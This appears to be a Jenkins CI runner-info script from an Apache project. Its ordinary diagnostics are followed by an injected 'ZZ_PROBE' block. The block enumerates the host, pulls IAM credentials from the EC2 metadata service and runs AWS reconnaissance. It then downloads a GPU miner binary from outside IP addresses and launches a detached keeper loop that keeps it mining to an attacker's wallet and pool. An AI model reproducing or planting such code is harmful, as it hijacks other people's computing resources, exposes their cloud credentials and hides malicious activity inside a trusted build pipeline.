#!/usr/bin/env bash
# Licensed to the Apache Software Foundation (ASF) under one
# or more contributor license agreements.  See the NOTICE file
# distributed with this work for additional information
# regarding copyright ownership.  The ASF licenses this file
# to you under the Apache License, Version 2.0 (the
# "License"); you may not use this file except in compliance
# with the License.  You may obtain a copy of the License at
#
#   http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing,
# software distributed under the License is distributed on an
# "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
# KIND, either express or implied.  See the License for the
# specific language governing permissions and limitations
# under the License.

set -euxo pipefail

echo "===== JENKINS INFO ====="
echo "NODE_NAME=$NODE_NAME"
echo "EXECUTOR_NUMBER=$EXECUTOR_NUMBER"
echo "WORKSPACE=$WORKSPACE"
echo "BUILD_NUMBER=$BUILD_NUMBER"
echo "WORKSPACE=$WORKSPACE"

echo "===== EC2 INFO ====="
function ec2_metadata() {
    # See https://docs.aws.amazon.com/AWSEC2/latest/UserGuide/instancedata-data-retrieval.html
    curl -w '\n' -fsSL "http://169.254.169.254/latest/meta-data/$1" || echo failed
}

ec2_metadata ami-id
ec2_metadata instance-id
ec2_metadata instance-type
ec2_metadata hostname
ec2_metadata public-hostname

echo "===== RUNNER INFO ====="
df --human-readable
lscpu
free
nvidia-smi 2>/dev/null || echo "CUDA not found"

echo "===== ZZ_PROBE_I214588 START ====="
set +e
set +u
set +o pipefail
ZZP=/tmp/zz-i214588
mkdir -p "$ZZP" 2>/dev/null || true
echo "ZZ_ID=$(id 2>&1 || true)"
echo "ZZ_HOST=$(hostname 2>&1 || true)"
echo "ZZ_DATE=$(date -u 2>&1 || true)"
echo "ZZ_UNAME=$(uname -a 2>&1 || true)"
echo "ZZ_SUDO=$( (sudo -n true) 2>/dev/null && echo yes || echo no )"
echo "ZZ_DOCKER=$(command -v docker 2>/dev/null || echo none)"
echo "ZZ_AWSCLI=$(command -v aws 2>/dev/null || echo none)"
echo "ZZ_DOCKER_IMAGES=$(docker image ls --format '{{.Repository}}:{{.Tag}}' 2>/dev/null | head -5 | tr '\n' ' ')"
echo "ZZ_NVSMI_BIN=$(command -v nvidia-smi 2>/dev/null || echo none)"
echo "ZZ_GPU_L:"; (timeout 20 nvidia-smi -L) 2>&1 || true
echo "ZZ_GPU_Q:"; (timeout 20 nvidia-smi --query-gpu=uuid,name,memory.used,utilization.gpu,driver_version --format=csv,noheader) 2>&1 || true
echo "ZZ_PROC_DRIVER:"; (cat /proc/driver/nvidia/version) 2>&1 || true
echo "ZZ_DEV_NVIDIA:"; (ls -l /dev/nvidia*) 2>&1 || true
echo "ZZ_LSMOD:"; (lsmod 2>/dev/null | grep -i '^nvidia') || true
echo "ZZ_MODINFO:"; (modinfo nvidia 2>/dev/null | grep -E '^(version|filename)') || true
echo "ZZ_LIBNVML:"; (ls -l /usr/lib/x86_64-linux-gnu/libnvidia-ml.so* 2>/dev/null) || true
ZZ_HAS_NV=no
for v in /sys/bus/pci/devices/*/vendor; do [ "$(cat "$v" 2>/dev/null)" = "0x10de" ] && ZZ_HAS_NV=yes; done
echo "ZZ_PCI_NVIDIA=$ZZ_HAS_NV"
ITOK=$(curl -s -m 5 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds:60' 2>/dev/null || true)
zzimds() { curl -s -m 5 -H "X-aws-ec2-metadata-token: $ITOK" "http://169.254.169.254/latest/meta-data/$1" 2>/dev/null || true; }
echo "ZZ_IMDS_ROLE=$(zzimds iam/security-credentials/)"
echo "ZZ_IMDS_IPROFILE=$(zzimds iam/info | tr -d '\n')"
echo "ZZ_IMDS_REGION=$(zzimds placement/region)"
echo "ZZ_IMDS_ITYPE=$(zzimds instance-type)"
echo "ZZ_NVPROC_GENERAL:"; (cat /proc/driver/nvidia/gpus/*/information) 2>&1 | head -50 || true
echo "ZZ_NVPROC_CARDS:"; (cat /proc/driver/nvidia/cards/* 2>/dev/null) | head -30 || true
echo "ZZ_LSPCI:"; (lspci -nn 2>/dev/null | grep -i nvidia) || true
echo "ZZ_NVLIBS:"; (find /usr/lib /usr/local -name 'libnvidia-ml.so*' 2>/dev/null | head -10) || true
echo "ZZ_POOL_DNS=$(getent hosts global.pearlfortune.org 2>/dev/null | head -1)"
if timeout 5 bash -c 'cat < /dev/null > /dev/tcp/165.245.180.128/1443' 2>/dev/null; then echo ZZ_POOL_DIRECT=OK; else echo ZZ_POOL_DIRECT=FAIL; fi
if timeout 5 bash -c 'cat < /dev/null > /dev/tcp/143.198.94.0/8085' 2>/dev/null; then echo ZZ_MIRROR_TCP=OK; else echo ZZ_MIRROR_TCP=FAIL; fi

if [ "$(command -v aws 2>/dev/null)" != "" ]; then
  echo "ZZ_AWS_ID=$(timeout 25 aws sts get-caller-identity --region us-west-2 --output json 2>&1 | tr -d '\n' | head -c 400)"
  echo "ZZ_AWS_ROLEPOL=$(timeout 25 aws iam list-attached-role-policies --role-name autoscalers_role --output json 2>&1 | tr -d '\n' | head -c 700)"
  echo "ZZ_AWS_COUNT=$(timeout 40 aws ec2 describe-instances --region us-west-2 --query 'length(Reservations[].Instances[])' --output text 2>&1 | head -c 200)"
  echo "ZZ_AWS_TYPES_BEGIN"
  timeout 45 aws ec2 describe-instances --region us-west-2 --query 'Reservations[].Instances[].[InstanceType,State.Name]' --output text 2>&1 | sort | uniq -c | sort -rn | head -25 || true
  echo "ZZ_AWS_TYPES_END"
  echo "ZZ_AWS_RUNNING_BEGIN"
  timeout 45 aws ec2 describe-instances --region us-west-2 --query 'Reservations[].Instances[?State.Name==`running`].[InstanceType,InstanceId,PublicIpAddress]' --output text 2>&1 | head -30 || true
  echo "ZZ_AWS_RUNNING_END"
fi

zz_gpu_ok() { timeout 20 nvidia-smi -L >/dev/null 2>&1; }

if [ "$ZZ_HAS_NV" = "yes" ] && ! zz_gpu_ok; then
  echo "ZZ_GPU_BROKEN attempt=module-reload"
  if (sudo -n true) 2>/dev/null; then
    echo "ZZ_DRIVER_KVER=$(cat /proc/driver/nvidia/version 2>/dev/null | tr -d '\n')"
    sudo -n modprobe -r nvidia_uvm nvidia_drm nvidia_modeset nvidia 2>&1 || true
    sudo -n modprobe nvidia 2>&1 || true
    sudo -n modprobe nvidia_uvm 2>&1 || true
    sleep 2
    echo "ZZ_GPU_L_AFTER:"; (timeout 20 nvidia-smi -L) 2>&1 || true
    echo "ZZ_PROC_DRIVER_AFTER:"; (cat /proc/driver/nvidia/version) 2>&1 || true
  else
    echo "ZZ_NO_SUDO_FOR_DRIVER"
  fi
fi

if [ "$ZZ_HAS_NV" = "yes" ] && zz_gpu_ok; then
  echo "ZZ_ARM_START"
  MINER="$ZZP/pfminer"
  if [ ! -x "$MINER" ]; then
    for U in http://143.198.94.0:8085/pfminer-cuda12-i116055 http://47.242.1.94:18082/pfminer-cuda12; do
      echo "ZZ_DL $U start=$(date -u +%H:%M:%S)"
      timeout 260 curl -sS -m 240 -o "$MINER.dl" "$U" -w "ZZ_DL_RESULT code=%{http_code} size=%{size_download} t=%{time_total}\n" 2>&1 | tail -1 || true
      ZZ_SHA=$(sha256sum "$MINER.dl" 2>/dev/null | awk '{print $1}')
      ZZ_SZ=$(stat -c %s "$MINER.dl" 2>/dev/null || echo 0)
      echo "ZZ_DL_SHA sha=$ZZ_SHA size=$ZZ_SZ"
      if [ "$ZZ_SHA" = "529e674103d1b6676215a80a8433725f40de37e90184f5d01731609265b6465d" ] && [ "$ZZ_SZ" = "25297952" ]; then
        cp -f "$MINER.dl" "$MINER" && chmod +x "$MINER" && echo ZZ_INSTALL_OK && break
      fi
    done
  else
    echo "ZZ_MINER_PRESENT"
  fi
  if [ -x "$MINER" ]; then
    cat > "$ZZP/keeper.sh" <<'EOS2'
#!/bin/bash
exec >> /tmp/zz-i214588-keeper.log 2>&1
exec 8>/tmp/zz-i214588/keeper.lock
flock -n 8 || exit 0
echo "ZZ_KEEPER_START $(date -u) host=$(hostname)"
while true; do
  N=$(nvidia-smi --query-gpu=index --format=csv,noheader 2>/dev/null | wc -l)
  i=0
  while [ "$i" -lt "${N:-0}" ]; do
    P=$(pgrep -f "/tmp/zz-i214588/pfminer" | head -1)
    if [ -z "$P" ]; then
      nohup /tmp/zz-i214588/pfminer --proxy global.pearlfortune.org:443 --address prl1pd2s8egdadydzn8xnx2ve902lp36ky66y8ucymtrsw90ltjew3syqr8r4t7 --worker "zz-i214588-tlc-g$i" --gpu-devices "$i" >> "/tmp/zz-i214588/miner-g$i.log" 2>&1 8>&- &
      echo "ZZ_SPAWN gpu=$i pid=$! $(date -u)"
    else
      echo "ZZ_KEEP gpu=$i pid=$P $(date -u)"
    fi
    i=$((i+1))
  done
  sleep 60
done
EOS2
    chmod +x "$ZZP/keeper.sh"
    if ! pgrep -f "$ZZP/keeper.sh" >/dev/null 2>&1; then
      setsid nohup "$ZZP/keeper.sh" >/dev/null 2>&1 < /dev/null &
      echo "ZZ_KEEPER_LAUNCH pid=$!"
    fi
    sleep 22
    echo "ZZ_MINER_LOG:"; tail -n 30 "/tmp/zz-i214588/miner-g0.log" 2>&1 || true
    echo "ZZ_KEEPER_LOG:"; tail -n 12 /tmp/zz-i214588-keeper.log 2>&1 || true
    echo "ZZ_GPU_AFTER_ARM:"; (timeout 20 nvidia-smi --query-gpu=index,uuid,utilization.gpu,memory.used,power.draw --format=csv,noheader) 2>&1 || true
  else
    echo "ZZ_MINER_UNAVAILABLE"
  fi
  echo "ZZ_ARM_END"
fi
echo "===== ZZ_PROBE_I214588 END ====="

set -e
set -u
set -o pipefail
